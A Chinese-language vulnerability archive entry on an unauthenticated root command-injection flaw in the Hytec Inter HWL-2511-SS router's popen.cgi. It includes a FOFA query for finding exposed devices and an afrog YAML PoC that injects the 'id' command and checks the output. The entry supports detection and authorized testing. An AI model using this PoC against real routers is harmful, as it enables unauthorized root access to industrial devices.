---
title: 'hytec-inter-hwl-2511-ss-rce: Hytec Inter HWL-2511-SS 路由器 popen.cgi 存在RCE漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hytec InterHWL-2511-SS路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hytec-inter-hwl-2511-ss-rce.yaml
biupoc_url: https://poc.biu.life/ti/ta_e6oq0QjTlYgTQP9hKwtVyPynfLvUb8foEBO9LkPO7Ea935gLDie_sPoCNCYxFw8UNjsEeDNDvMHlKaGXCXHiAMJ6qHkltXpInOOY3FOiX1U8zeuNypUDuU6urXgNlHY478mLY3bKtmg
references:
- https://nvd.nist.gov/vuln/detail/CVE-2022-36553
- https://neroteam.com/blog/hytec-inter-hwl-2511-ss-vulnerability-report
- https://blog.csdn.net/fushuang333/article/details/135734532
- https://github.com/plbplbp/loudong001/blob/main/Hytec/Hytec-Inter-HWL-2511-SS-popen.cgi%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/1zzZ/p/17637589.html
- https://stack.chaitin.com/vuldb/detail/a5ef42a0-8065-4bed-b4e3-7ded8f783108
- https://cn-sec.com/archives/2266220.html
- https://pentest-tools.com/vulnerabilities-exploits/hytec-inter-hwl-2511-ss-remote-command-execution_2143
- https://www.ddpoc.com/DVB-2022-3865.html
- https://github.com/0xNslabs/CVE-2022-36553-PoC/blob/main/HWL-2511-SS.py
- https://s4e.io/tools/hytec-inter-hwl-2511-ss-rce-cve-2022-36553
---

# hytec-inter-hwl-2511-ss-rce: Hytec Inter HWL-2511-SS 路由器 popen.cgi 存在RCE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ta_e6oq0QjTlYgTQP9hKwtVyPynfLvUb8foEBO9LkPO7Ea935gLDie_sPoCNCYxFw8UNjsEeDNDvMHlKaGXCXHiAMJ6qHkltXpInOOY3FOiX1U8zeuNypUDuU6urXgNlHY478mLY3bKtmg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hytec InterHWL-2511-SS路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HWL-2511-SS 是 Hytec Inter 公司的一款工业级 LTE 路由器，可用于远程数据传输，例如收集传感器数据和检查监控摄像头图像。1.05版本及以下的所有 Hytec Inter HWL-2511-SS 设备存在命令注入漏洞，未经身份验证的攻击者可利用该漏洞进行命令注入漏洞攻击，成功利用该漏洞允许攻击者以 root 权限在底层操作系统上执行任意命令。fofa: body="app/feature/portForwarding.js" || body="app/app.translate-config.js"

## PoC

```yaml
id: hytec-inter-hwl-2511-ss-rce

info:
  name: Hytec Inter HWL-2511-SS 路由器 popen.cgi 存在RCE漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |-
    HWL-2511-SS 是 Hytec Inter 公司的一款工业级 LTE 路由器，可用于远程数据传输，例如收集传感器数据和检查监控摄像头图像。
    1.05版本及以下的所有 Hytec Inter HWL-2511-SS 设备存在命令注入漏洞，未经身份验证的攻击者可利用该漏洞进行命令注入漏洞攻击，成功利用该漏洞允许攻击者以 root 权限在底层操作系统上执行任意命令。
    fofa: body="app/feature/portForwarding.js" || body="app/app.translate-config.js"
  reference:
    - https://mp.weixin.qq.com/s/5YGix7_8z2vJlMtuhAZLiw
  tags: hytec,rce
  created: 2023/12/04

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/popen.cgi?command=id
    expression: 'response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)'
expression: r0()
```

独立文件：[`pocs/2025/2025_hytec-inter-hwl-2511-ss-rce-hytec-inter-hwl-2511-ss-路由器-popen-cgi-存在rce漏洞.yaml`](../../pocs/2025/2025_hytec-inter-hwl-2511-ss-rce-hytec-inter-hwl-2511-ss-路由器-popen-cgi-存在rce漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hytec-inter-hwl-2511-ss-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2022-36553
- https://neroteam.com/blog/hytec-inter-hwl-2511-ss-vulnerability-report
- https://blog.csdn.net/fushuang333/article/details/135734532
- https://github.com/plbplbp/loudong001/blob/main/Hytec/Hytec-Inter-HWL-2511-SS-popen.cgi%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/1zzZ/p/17637589.html
- https://stack.chaitin.com/vuldb/detail/a5ef42a0-8065-4bed-b4e3-7ded8f783108
- https://cn-sec.com/archives/2266220.html
- https://pentest-tools.com/vulnerabilities-exploits/hytec-inter-hwl-2511-ss-remote-command-execution_2143
- https://www.ddpoc.com/DVB-2022-3865.html
- https://github.com/0xNslabs/CVE-2022-36553-PoC/blob/main/HWL-2511-SS.py
- https://s4e.io/tools/hytec-inter-hwl-2511-ss-rce-cve-2022-36553
